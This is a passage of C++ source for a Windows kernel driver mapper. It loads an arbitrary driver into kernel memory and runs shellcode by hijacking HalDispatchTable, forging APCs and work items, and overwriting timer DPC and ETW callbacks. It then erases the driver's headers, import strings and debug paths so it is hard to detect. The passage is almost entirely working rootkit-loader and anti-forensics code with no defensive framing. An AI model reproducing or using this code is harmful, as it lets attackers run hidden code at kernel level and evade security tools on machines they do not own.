        LOG_ERROR("CRITICAL: Failed to restore HalDispatchTable[1]!");
        Sleep(10);
        KernelMemory::WriteToPool(targetSlot, &originalValue, sizeof(originalValue));
        KernelMemory::Write(targetSlot, originalValue);
    }

    LOG_INFO("HalDispatchTable[1] restored");

    Sleep(50);

    uint64_t beaconValue = 0;
    if (!KernelMemory::ReadFromPool(beaconAddr, &beaconValue, sizeof(beaconValue))) {
        KernelMemory::Read(beaconAddr, beaconValue);
    }

    if (beaconValue == 0xDEADC0DE600DB33F) {
        LOG_INFO("Beacon confirmed! Shellcode executed successfully.");
        return true;
    }

    LOG_ERROR("HalDispatch beacon missing (got 0x%llX) — shellcode did not run", beaconValue);
    return false;
}

bool DriverMapper::ExecuteViaAPC(uint64_t shellcodeAddr, const std::vector<uint8_t>& shellcode, uint64_t ntoskrnl) {

    InitializeOffsets();

    uint64_t PsInitialSystemProcess = GetKernelExport(ntoskrnl, "PsInitialSystemProcess");
    if (PsInitialSystemProcess == 0) {
        LOG_DEBUG("PsInitialSystemProcess not found");
        return false;
    }

    uint64_t systemProcess = 0;
    if (!KernelMemory::Read(PsInitialSystemProcess, systemProcess)) {
        return false;
    }

    LOG_DEBUG("System EPROCESS: 0x%llX", systemProcess);

    uint64_t threadListHead = systemProcess + g_Offsets.ThreadListHeadOffset;
    uint64_t currentEntry = 0;
    if (!KernelMemory::Read(threadListHead, currentEntry)) {
        return false;
    }

    uint64_t targetThread = 0;
    int threadCount = 0;

    while (currentEntry != 0 && currentEntry != threadListHead && threadCount < 100) {
        uint64_t ethread = currentEntry - g_Offsets.ThreadListEntryOffset;

        uint64_t tcb = ethread;

        uint8_t threadState = 0;
        if (KernelMemory::Read(ethread + 0x164, threadState)) {

            if (threadState == 5) {
                targetThread = ethread;
                break;
            }

            if (targetThread == 0 && (threadState == 1 || threadState == 2)) {
                targetThread = ethread;
            }
        }

        uint64_t nextEntry = 0;
        if (!KernelMemory::Read(currentEntry, nextEntry)) break;
        currentEntry = nextEntry;
        threadCount++;
    }

    if (targetThread == 0) {
        LOG_DEBUG("No suitable thread found");
        return false;
    }

    LOG_DEBUG("Target ETHREAD: 0x%llX (scanned %d threads)", targetThread, threadCount);

    if (!KernelMemory::Write(shellcodeAddr, shellcode.data(), shellcode.size())) {
        return false;
    }

    uint64_t kapcAddr = shellcodeAddr + ((shellcode.size() + 0xF) & ~0xF);

    uint8_t kapc[0x70] = {0};

    kapc[0x00] = 0x12;
    kapc[0x01] = 0x00;
    kapc[0x02] = 0x58;

    *(uint64_t*)&kapc[0x08] = targetThread;

    *(uint64_t*)&kapc[0x10] = kapcAddr + 0x10;
    *(uint64_t*)&kapc[0x18] = kapcAddr + 0x10;

    *(uint64_t*)&kapc[0x20] = shellcodeAddr;

    *(uint64_t*)&kapc[0x28] = 0;

    *(uint64_t*)&kapc[0x30] = 0;

    *(uint64_t*)&kapc[0x50] = 0;
    *(uint64_t*)&kapc[0x58] = 0;
    *(uint64_t*)&kapc[0x60] = 0;

    kapc[0x68] = 0;

    kapc[0x69] = 0;

    kapc[0x6A] = 1;

    if (!KernelMemory::Write(kapcAddr, kapc, sizeof(kapc))) {
        LOG_ERROR("Failed to write KAPC structure");
        return false;
    }

    LOG_DEBUG("KAPC at: 0x%llX", kapcAddr);

    uint64_t apcStateOffset = 0x98;
    uint64_t apcListHeadAddr = targetThread + apcStateOffset;

    uint64_t listHead[2] = {0};
    if (!KernelMemory::Read(apcListHeadAddr, listHead, sizeof(listHead))) {
        LOG_ERROR("Failed to read APC list head");
        return false;
    }

    LOG_DEBUG("Current APC list: Flink=0x%llX Blink=0x%llX", listHead[0], listHead[1]);

    uint64_t apcListEntry = kapcAddr + 0x10;

    if (listHead[0] == apcListHeadAddr) {

        uint64_t newEntry[2] = {apcListHeadAddr, apcListHeadAddr};
        if (!KernelMemory::Write(apcListEntry, newEntry, sizeof(newEntry))) {
            return false;
        }

        uint64_t newHead[2] = {apcListEntry, apcListEntry};
        if (!KernelMemory::Write(apcListHeadAddr, newHead, sizeof(newHead))) {
            return false;
        }
    } else {

        uint64_t oldTail = listHead[1];

        uint64_t newEntry[2] = {apcListHeadAddr, oldTail};
        if (!KernelMemory::Write(apcListEntry, newEntry, sizeof(newEntry))) {
            return false;
        }

        if (!KernelMemory::Write(oldTail, apcListEntry)) {
            return false;
        }

        if (!KernelMemory::Write(apcListHeadAddr + 8, apcListEntry)) {
            return false;
        }
    }

    LOG_INFO("APC inserted into thread queue");

    uint64_t apcPendingOffset = apcStateOffset + 0x28;
    uint8_t apcPending = 1;

    if (!KernelMemory::Write(targetThread + apcPendingOffset, apcPending)) {
        LOG_ERROR("Failed to set KernelApcPending");
        return false;
    }

    int16_t specialApcDisable = 0;
    KernelMemory::Write(targetThread + 0x1E4, specialApcDisable);

    LOG_INFO("KernelApcPending set, waiting for APC delivery...");

    Sleep(500);

    uint64_t currentList[2] = {0};
    KernelMemory::Read(apcListHeadAddr, currentList, sizeof(currentList));

    if (currentList[0] == apcListEntry || currentList[1] == apcListEntry) {

        if (listHead[0] == apcListHeadAddr) {

            KernelMemory::Write(apcListHeadAddr, listHead, sizeof(listHead));
        }
        LOG_DEBUG("APC may not have been delivered - manual trigger needed");
    }

    apcPending = 0;
    KernelMemory::Write(targetThread + apcPendingOffset, apcPending);

    LOG_INFO("APC injection completed");
    return true;
}

bool DriverMapper::ExecuteViaTimerDPC(uint64_t shellcodeAddr, const std::vector<uint8_t>& shellcode, uint64_t ntoskrnl) {

    uint64_t KiProcessorBlock = GetKernelExport(ntoskrnl, "KiProcessorBlock");
    if (KiProcessorBlock == 0) {
        LOG_DEBUG("KiProcessorBlock not found");
        return false;
    }

    uint64_t prcb = 0;
    if (!KernelMemory::Read(KiProcessorBlock, prcb)) {
        LOG_DEBUG("Failed to read KPRCB");
        return false;
    }

    InitializeOffsets();

    uint64_t timerTableOffset = g_Offsets.TimerTableOffset;
    uint64_t timerTable = prcb + timerTableOffset;

    LOG_DEBUG("Timer table at: 0x%llX", timerTable);

    if (!KernelMemory::Write(shellcodeAddr, shellcode.data(), shellcode.size())) {
        return false;
    }

    for (int i = 0; i < 256; i++) {
        uint64_t entryAddr = timerTable + (i * 0x20);

        if (Superfetch::TranslateVA(entryAddr) == 0) continue;

        uint64_t listHead[2] = {0};
        if (!KernelMemory::Read(entryAddr, listHead, sizeof(listHead))) continue;

        if (listHead[0] == 0 || listHead[0] == entryAddr) continue;

        uint64_t timerAddr = listHead[0] - 0x00;
        uint64_t dpcOffset = g_Offsets.KTimerDpcOffset;
        uint64_t dpcAddr = 0;

        if (!KernelMemory::Read(timerAddr + dpcOffset, dpcAddr)) continue;
        if (dpcAddr == 0) continue;

        uint64_t dpcRoutineOffset = g_Offsets.DpcRoutineOffset;
        uint64_t originalRoutine = 0;

        if (!KernelMemory::Read(dpcAddr + dpcRoutineOffset, originalRoutine)) continue;
        if (originalRoutine == 0) continue;

        LOG_DEBUG("Found DPC at 0x%llX with routine 0x%llX", dpcAddr, originalRoutine);

        uint64_t beaconFromShellcode = 0, targetFromShellcode = 0;
        GetShellcodeAddresses(shellcode, beaconFromShellcode, targetFromShellcode);

        std::vector<uint8_t> patchedShellcode = BuildShellcode(
            targetFromShellcode,
            originalRoutine,
            beaconFromShellcode
        );

        if (!KernelMemory::Write(shellcodeAddr, patchedShellcode.data(), patchedShellcode.size())) {
            continue;
        }

        if (!KernelMemory::Write(dpcAddr + dpcRoutineOffset, shellcodeAddr)) {
            continue;
        }

        LOG_INFO("DPC hijacked, waiting for timer expiration...");

        Sleep(500);

        if (!KernelMemory::Write(dpcAddr + dpcRoutineOffset, originalRoutine)) {
            LOG_ERROR("CRITICAL: Failed to restore DPC routine!");
        }

        LOG_INFO("Timer DPC execution completed");
        return true;
    }

    LOG_DEBUG("No suitable timer DPC found");
    return false;
}

bool DriverMapper::ExecuteViaETW(uint64_t shellcodeAddr, const std::vector<uint8_t>& shellcode, uint64_t ntoskrnl) {

    if (!KernelMemory::Write(shellcodeAddr, shellcode.data(), shellcode.size())) {
        return false;
    }

    IMAGE_DOS_HEADER dosHeader;
    if (!KernelMemory::Read(ntoskrnl, dosHeader)) return false;

    IMAGE_NT_HEADERS64 ntHeaders;
    if (!KernelMemory::Read(ntoskrnl + dosHeader.e_lfanew, ntHeaders)) return false;

    uint64_t sectionAddr = ntoskrnl + dosHeader.e_lfanew + sizeof(IMAGE_NT_HEADERS64);

    for (WORD i = 0; i < ntHeaders.FileHeader.NumberOfSections; i++) {
        IMAGE_SECTION_HEADER section;
        if (!KernelMemory::Read(sectionAddr + i * sizeof(IMAGE_SECTION_HEADER), section)) {
            continue;
        }

        char sectionName[9] = {0};
        memcpy(sectionName, section.Name, 8);

        if (strstr(sectionName, "PAGE") == nullptr) continue;
        if (!(section.Characteristics & IMAGE_SCN_MEM_WRITE)) continue;

        uint64_t sectionStart = ntoskrnl + section.VirtualAddress;
        size_t scanSize = min((size_t)section.Misc.VirtualSize, (size_t)0x50000);

        for (uint64_t addr = sectionStart; addr < sectionStart + scanSize; addr += 8) {

            if (Superfetch::TranslateVA(addr) == 0) continue;

            uint64_t value = 0;
            if (!KernelMemory::Read(addr, value)) continue;

            if (value < ntoskrnl || value >= ntoskrnl + ntHeaders.OptionalHeader.SizeOfImage) {
                continue;
            }

            uint8_t prologue[4];
            if (!KernelMemory::Read(value, prologue, sizeof(prologue))) continue;

            bool isFunction = false;
            if (prologue[0] == 0x48 && prologue[1] == 0x89) isFunction = true;
            if (prologue[0] == 0x48 && prologue[1] == 0x83) isFunction = true;
            if (prologue[0] == 0x40 && prologue[1] == 0x55) isFunction = true;
            if (prologue[0] == 0x48 && prologue[1] == 0x8B) isFunction = true;

            if (!isFunction) continue;

            uint64_t originalCallback = value;

            uint64_t beaconFromShellcode = 0, targetFromShellcode = 0;
            GetShellcodeAddresses(shellcode, beaconFromShellcode, targetFromShellcode);

            std::vector<uint8_t> patchedShellcode = BuildShellcode(
                targetFromShellcode,
                originalCallback,
                beaconFromShellcode
            );

            if (!KernelMemory::Write(shellcodeAddr, patchedShellcode.data(), patchedShellcode.size())) {
                continue;
            }

            if (!KernelMemory::Write(addr, shellcodeAddr)) {
                continue;
            }

            LOG_DEBUG("ETW callback hijacked at 0x%llX", addr);

            Sleep(200);

            KernelMemory::Write(addr, originalCallback);

            LOG_INFO("ETW callback execution completed");
            return true;
        }
    }

    LOG_DEBUG("No suitable ETW callback found");
    return false;
}

bool DriverMapper::ExecuteViaWorkItem(uint64_t shellcodeAddr, const std::vector<uint8_t>& shellcode, uint64_t ntoskrnl) {

    uint64_t ExpWorkerQueue = 0;

    uint64_t ExQueueWorkItem = GetKernelExport(ntoskrnl, "ExQueueWorkItem");
    if (ExQueueWorkItem == 0) {
        LOG_DEBUG("ExQueueWorkItem not found");
        return false;
    }

    if (!KernelMemory::Write(shellcodeAddr, shellcode.data(), shellcode.size())) {
        return false;
    }

    uint8_t funcCode[0x100];
    if (!KernelMemory::Read(ExQueueWorkItem, funcCode, sizeof(funcCode))) {
        return false;
    }

    for (int i = 0; i < sizeof(funcCode) - 7; i++) {
        if (funcCode[i] == 0x48 && funcCode[i+1] == 0x8D &&
            (funcCode[i+2] == 0x0D || funcCode[i+2] == 0x15 || funcCode[i+2] == 0x05)) {

            int32_t offset = *(int32_t*)&funcCode[i+3];
            uint64_t targetAddr = ExQueueWorkItem + i + 7 + offset;

            if (Superfetch::TranslateVA(targetAddr) != 0) {
                ExpWorkerQueue = targetAddr;
                break;
            }
        }
    }

    if (ExpWorkerQueue == 0) {
        LOG_DEBUG("Could not find ExpWorkerQueue");
        return false;
    }

    LOG_DEBUG("ExpWorkerQueue at: 0x%llX", ExpWorkerQueue);

    uint64_t workItemAddr = shellcodeAddr + ((shellcode.size() + 0xF) & ~0xF);

    uint8_t workItem[0x20] = {0};

    *(uint64_t*)&workItem[0x00] = workItemAddr;
    *(uint64_t*)&workItem[0x08] = workItemAddr;

    *(uint64_t*)&workItem[0x10] = shellcodeAddr;

    *(uint64_t*)&workItem[0x18] = 0;

    if (!KernelMemory::Write(workItemAddr, workItem, sizeof(workItem))) {
        LOG_ERROR("Failed to write WORK_QUEUE_ITEM");
        return false;
    }

    LOG_DEBUG("WORK_QUEUE_ITEM at: 0x%llX", workItemAddr);

    uint64_t entryListHeadOffset = 0x18;
    uint64_t workQueueEntryList = ExpWorkerQueue + entryListHeadOffset;

    uint64_t listHead[2] = {0};
    if (!KernelMemory::Read(workQueueEntryList, listHead, sizeof(listHead))) {
        LOG_ERROR("Failed to read work queue entry list");
        return false;
    }

    LOG_DEBUG("Work queue list: Flink=0x%llX Blink=0x%llX", listHead[0], listHead[1]);

    uint64_t workItemListEntry = workItemAddr;

    if (listHead[0] == workQueueEntryList) {

        uint64_t newEntry[2] = {workQueueEntryList, workQueueEntryList};
        if (!KernelMemory::Write(workItemListEntry, newEntry, sizeof(newEntry))) {
            return false;
        }

        uint64_t newHead[2] = {workItemListEntry, workItemListEntry};
        if (!KernelMemory::Write(workQueueEntryList, newHead, sizeof(newHead))) {
            return false;
        }
    } else {

        uint64_t oldFirst = listHead[0];

        uint64_t newEntry[2] = {oldFirst, workQueueEntryList};
        if (!KernelMemory::Write(workItemListEntry, newEntry, sizeof(newEntry))) {
            return false;
        }

        if (!KernelMemory::Write(oldFirst + 8, workItemListEntry)) {
            return false;
        }

        if (!KernelMemory::Write(workQueueEntryList, workItemListEntry)) {
            return false;
        }
    }

    LOG_INFO("Work item inserted into queue");

    int32_t signalState = 0;
    KernelMemory::Read(ExpWorkerQueue + 0x04, signalState);
    signalState++;
    KernelMemory::Write(ExpWorkerQueue + 0x04, signalState);

    LOG_INFO("Work queue signaled, waiting for worker thread...");

    Sleep(500);

    uint64_t currentHead[2] = {0};
    KernelMemory::Read(workQueueEntryList, currentHead, sizeof(currentHead));

    if (currentHead[0] == workItemListEntry) {

        uint64_t nextEntry = 0;
        KernelMemory::Read(workItemListEntry, nextEntry);

        if (nextEntry == workQueueEntryList) {

            KernelMemory::Write(workQueueEntryList, listHead, sizeof(listHead));
        } else {

            KernelMemory::Write(workQueueEntryList, nextEntry);

            KernelMemory::Write(nextEntry + 8, workQueueEntryList);
        }
        LOG_DEBUG("Work item removed from queue");
    }

    signalState--;
    KernelMemory::Write(ExpWorkerQueue + 0x04, signalState);

    LOG_INFO("Work item injection completed");
    return true;
}

uint64_t DriverMapper::FindSafeHijackTarget(uint64_t ntoskrnl) {

    IMAGE_DOS_HEADER dosHeader;
    if (!KernelMemory::Read(ntoskrnl, dosHeader)) return 0;

    IMAGE_NT_HEADERS64 ntHeaders;
    if (!KernelMemory::Read(ntoskrnl + dosHeader.e_lfanew, ntHeaders)) return 0;

    uint64_t sectionAddr = ntoskrnl + dosHeader.e_lfanew + sizeof(IMAGE_NT_HEADERS64);

    for (WORD i = 0; i < ntHeaders.FileHeader.NumberOfSections; i++) {
        IMAGE_SECTION_HEADER section;
        if (!KernelMemory::Read(sectionAddr + i * sizeof(IMAGE_SECTION_HEADER), section)) {
            continue;
        }

        if (!(section.Characteristics & IMAGE_SCN_MEM_WRITE)) continue;
        if (section.Characteristics & IMAGE_SCN_MEM_EXECUTE) continue;

        if (section.Misc.VirtualSize < 0x1000) continue;

        uint64_t sectionStart = ntoskrnl + section.VirtualAddress;

        for (uint64_t addr = sectionStart; addr < sectionStart + min((size_t)section.Misc.VirtualSize, (size_t)0x10000); addr += 8) {

            if (Superfetch::TranslateVA(addr) == 0) continue;

            uint64_t value = 0;
            if (!KernelMemory::Read(addr, value)) continue;

            if (value >= ntoskrnl && value < ntoskrnl + ntHeaders.OptionalHeader.SizeOfImage) {

                uint16_t prologue = 0;
                if (!KernelMemory::Read(value, prologue)) continue;

                if (prologue == 0x8B48 ||
                    prologue == 0x8948 ||
                    prologue == 0xFF48 ||
                    prologue == 0x5540 ||
                    prologue == 0xEC83) {

                    LOG_DEBUG("Found potential hijack target at 0x%llX -> 0x%llX", addr, value);
                    return addr;
                }
            }
        }
    }

    return 0;
}

bool DriverMapper::ExecuteDirect(uint64_t entryPointAddr) {

    LOG_DEBUG("Attempting direct execution via system call...");

    LOG_INFO("Driver mapped successfully!");
    LOG_INFO("Entry point: 0x%llX", entryPointAddr);
    LOG_INFO("To execute manually, attach a kernel debugger and run:");
    LOG_INFO("  .call (NTSTATUS(__stdcall*)(void*,void*))0x%llX(0, 0)", entryPointAddr);

    return true;
}

bool DriverMapper::ExecuteFallback(uint64_t entryPointAddr) {

    LOG_DEBUG("Using fallback execution method...");

    LOG_INFO("Driver mapped successfully!");
    LOG_INFO("Automatic execution not available - use one of these methods:");
    LOG_INFO("  1. Kernel debugger: .call 0x%llX(0, 0)", entryPointAddr);
    LOG_INFO("  2. Another exploit primitive with code execution");
    LOG_INFO("  3. Custom DPC/timer injection");

    return true;
}

uint64_t DriverMapper::MapDriver(const std::string& driverPath) {

    LOG_DEBUG("Mapping driver from: %s", driverPath.c_str());

    std::ifstream file(driverPath, std::ios::binary | std::ios::ate);
    if (!file.is_open()) {
        LOG_ERROR("Failed to open driver file: %s", driverPath.c_str());
        return 0;
    }

    size_t fileSize = (size_t)file.tellg();
    file.seekg(0, std::ios::beg);

    std::vector<uint8_t> driverData(fileSize);
    file.read((char*)driverData.data(), fileSize);
    file.close();

    return MapDriverFromMemory(driverData);
}

uint64_t DriverMapper::MapDriverFromMemory(const std::vector<uint8_t>& driverData) {
    LOG_INFO("Starting driver mapping process...");

    if (IsHvciOrVbsActive()) {
        LOG_ERROR("HVCI / Memory Integrity / VBS active - aborting manual map to prevent BSOD");
        return 0;
    }

    PEInfo peInfo;
    if (!ParsePE(driverData, peInfo)) {
        return 0;
    }

    if (peInfo.entryPoint == 0 || peInfo.entryPoint >= peInfo.imageSize) {
        LOG_ERROR("Invalid entry point 0x%llX (imageSize=0x%llX)", peInfo.entryPoint, peInfo.imageSize);
        return 0;
    }

    uint64_t kernelBase = AllocateKernelMemory(peInfo.imageSize);
    if (kernelBase == 0) {
        return 0;
    }

    if (!MapSections(kernelBase, driverData, peInfo)) {
        KernelMemory::FreeGuardedRegion(kernelBase, peInfo.imageSize);
        return 0;
    }

    if (!ProcessRelocations(kernelBase, driverData, peInfo)) {
        KernelMemory::FreeGuardedRegion(kernelBase, peInfo.imageSize);
        return 0;
    }

    if (!ResolveImports(kernelBase, driverData, peInfo)) {
        KernelMemory::FreeGuardedRegion(kernelBase, peInfo.imageSize);
        return 0;
    }

    // Scrub debug directory + RSDS PDB paths from .rdata before execution.
    {
        const auto& dbgDir = peInfo.ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DEBUG];
        if (dbgDir.VirtualAddress && dbgDir.Size &&
            dbgDir.VirtualAddress + dbgDir.Size <= peInfo.imageSize &&
            dbgDir.VirtualAddress < driverData.size()) {
            const DWORD count = dbgDir.Size / sizeof(IMAGE_DEBUG_DIRECTORY);
            std::vector<IMAGE_DEBUG_DIRECTORY> entries(count);
            if (KernelMemory::ReadFromPool(kernelBase + dbgDir.VirtualAddress, entries.data(), count * sizeof(IMAGE_DEBUG_DIRECTORY))) {
                for (DWORD i = 0; i < count; ++i) {
                    if (entries[i].AddressOfRawData && entries[i].SizeOfData &&
                        entries[i].AddressOfRawData + entries[i].SizeOfData <= peInfo.imageSize) {
                        std::vector<uint8_t> z(entries[i].SizeOfData, 0);
                        KernelMemory::WriteToPool(kernelBase + entries[i].AddressOfRawData, z.data(), z.size());
                    }
                }
            }
            std::vector<uint8_t> zd(dbgDir.Size, 0);
            KernelMemory::WriteToPool(kernelBase + dbgDir.VirtualAddress, zd.data(), zd.size());
        }
    }

    // Scrub import metadata strings (DLL names, Hint/Name strings, OriginalFirstThunk, descriptors)
    // while keeping resolved FirstThunk IAT pointers intact.
    {
        const auto& impDir = peInfo.ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
        if (impDir.VirtualAddress && impDir.Size && impDir.VirtualAddress + impDir.Size <= peInfo.imageSize) {
            std::vector<uint8_t> impBuf(impDir.Size);
            if (KernelMemory::ReadFromPool(kernelBase + impDir.VirtualAddress, impBuf.data(), impDir.Size)) {
                auto* desc = reinterpret_cast<const IMAGE_IMPORT_DESCRIPTOR*>(impBuf.data());
                const size_t maxDesc = impDir.Size / sizeof(IMAGE_IMPORT_DESCRIPTOR);
                for (size_t i = 0; i < maxDesc && desc[i].Name != 0; ++i) {
                    if (desc[i].Name < peInfo.imageSize) {
                        char dll[256]{};
                        if (KernelMemory::ReadFromPool(kernelBase + desc[i].Name, dll, sizeof(dll) - 1)) {
                            size_t len = strnlen(dll, sizeof(dll) - 1) + 1;
                            if (desc[i].Name + len <= peInfo.imageSize) {
                                std::vector<uint8_t> z(len, 0);
                                KernelMemory::WriteToPool(kernelBase + desc[i].Name, z.data(), z.size());
                            }
                        }
                    }
                    uint64_t oft = desc[i].OriginalFirstThunk;
                    if (oft && oft + 8 <= peInfo.imageSize) {
                        for (size_t j = 0; oft + j * 8 + 8 <= peInfo.imageSize; ++j) {
                            uint64_t tv = 0;
                            if (!KernelMemory::ReadFromPool(kernelBase + oft + j * 8, &tv, sizeof(tv)) || tv == 0)
                                break;
                            if (!(tv & 0x8000000000000000ULL) && tv + 2 < peInfo.imageSize) {
                                char fn[256]{};
                                if (KernelMemory::ReadFromPool(kernelBase + tv + 2, fn, sizeof(fn) - 1)) {
                                    size_t flen = strnlen(fn, sizeof(fn) - 1) + 3;
                                    if (tv + flen <= peInfo.imageSize) {
                                        std::vector<uint8_t> z(flen, 0);
                                        KernelMemory::WriteToPool(kernelBase + tv, z.data(), z.size());
                                    }
                                }
                            }
                            uint64_t z64 = 0;
                            KernelMemory::WriteToPool(kernelBase + oft + j * 8, &z64, sizeof(z64));
                        }
                    }
                }
                std::vector<uint8_t> zi(impDir.Size, 0);
                KernelMemory::WriteToPool(kernelBase + impDir.VirtualAddress, zi.data(), zi.size());
            }
        }
        const auto& relocDir = peInfo.ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (relocDir.VirtualAddress && relocDir.Size && relocDir.VirtualAddress + relocDir.Size <= peInfo.imageSize) {
            std::vector<uint8_t> zr(relocDir.Size, 0);
            KernelMemory::WriteToPool(kernelBase + relocDir.VirtualAddress, zr.data(), zr.size());
        }
    }

    // Scramble PE headers and discardable sections (PRNG noise, zero MZ/PE remnants), then enforce RX/RO/RW.
    {
        auto fill_noise = [](std::vector<uint8_t>& buf) {
            uint64_t s = __rdtsc() ^ GetTickCount64() ^ 0x9E3779B97F4A7C15ULL;
            for (size_t i = 0; i < buf.size(); ++i) {
                s ^= s >> 12; s ^= s << 25; s ^= s >> 27;
                buf[i] = static_cast<uint8_t>((s * 0x2545F4914F6CDD1DULL) >> 56);
            }
        };
        size_t wipeHdr = peInfo.ntHeaders.OptionalHeader.SizeOfHeaders;
        if (!peInfo.sections.empty() && peInfo.sections[0].VirtualAddress < wipeHdr) {
            wipeHdr = peInfo.sections[0].VirtualAddress;
        }
        if (wipeHdr > 0) {
            std::vector<uint8_t> noise(wipeHdr);
            fill_noise(noise);
            KernelMemory::WriteToPool(kernelBase, noise.data(), noise.size());
            KernelMemory::SetGuardedProtection(kernelBase, (wipeHdr + 0xFFFull) & ~0xFFFull, 0x02 /*PAGE_READONLY*/);
        }
        for (const auto& sec : peInfo.sections) {
            const uint64_t secVa = kernelBase + sec.VirtualAddress;
            const size_t secSize = ((sec.Misc.VirtualSize ? sec.Misc.VirtualSize : sec.SizeOfRawData) + 0xFFFull) & ~0xFFFull;
            if (!secSize) continue;
            if ((sec.Characteristics & IMAGE_SCN_MEM_DISCARDABLE) ||
                strncmp((const char*)sec.Name, ".reloc", 8) == 0 ||
                strncmp((const char*)sec.Name, ".edata", 8) == 0) {
                std::vector<uint8_t> noise(secSize);
                fill_noise(noise);
                KernelMemory::WriteToPool(secVa, noise.data(), noise.size());
                KernelMemory::SetGuardedProtection(secVa, secSize, 0x02 /*PAGE_READONLY*/);
                continue;
            }
            uint32_t prot = 0x02; /*PAGE_READONLY*/
            const bool isExec = (sec.Characteristics & IMAGE_SCN_MEM_EXECUTE) &&
                                !(sec.Characteristics & IMAGE_SCN_MEM_WRITE);
            if (sec.Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                prot = (sec.Characteristics & IMAGE_SCN_MEM_WRITE) ? 0x04 : 0x20 /*PAGE_EXECUTE_READ*/;
            } else if (sec.Characteristics & IMAGE_SCN_MEM_WRITE) {
                prot = 0x04 /*PAGE_READWRITE*/;
            }
            if (!KernelMemory::SetGuardedProtection(secVa, secSize, prot) && isExec) {
                LOG_ERROR("Failed to set RX protection on section %.8s (0x%llX)", sec.Name, secVa);
                KernelMemory::FreeGuardedRegion(kernelBase, peInfo.imageSize);
                return 0;
            }
        }
    }

    if (!CallEntryPoint(kernelBase, peInfo.entryPoint, peInfo.imageSize)) {
        LOG_ERROR("Driver entry point failed");
        KernelMemory::FreeGuardedRegion(kernelBase, peInfo.imageSize);
        return 0;
    }

    LOG_INFO("*** DRIVER MAPPED AND EXECUTED ***");
    LOG_INFO("Base address: 0x%llX", kernelBase);
    return kernelBase;
}
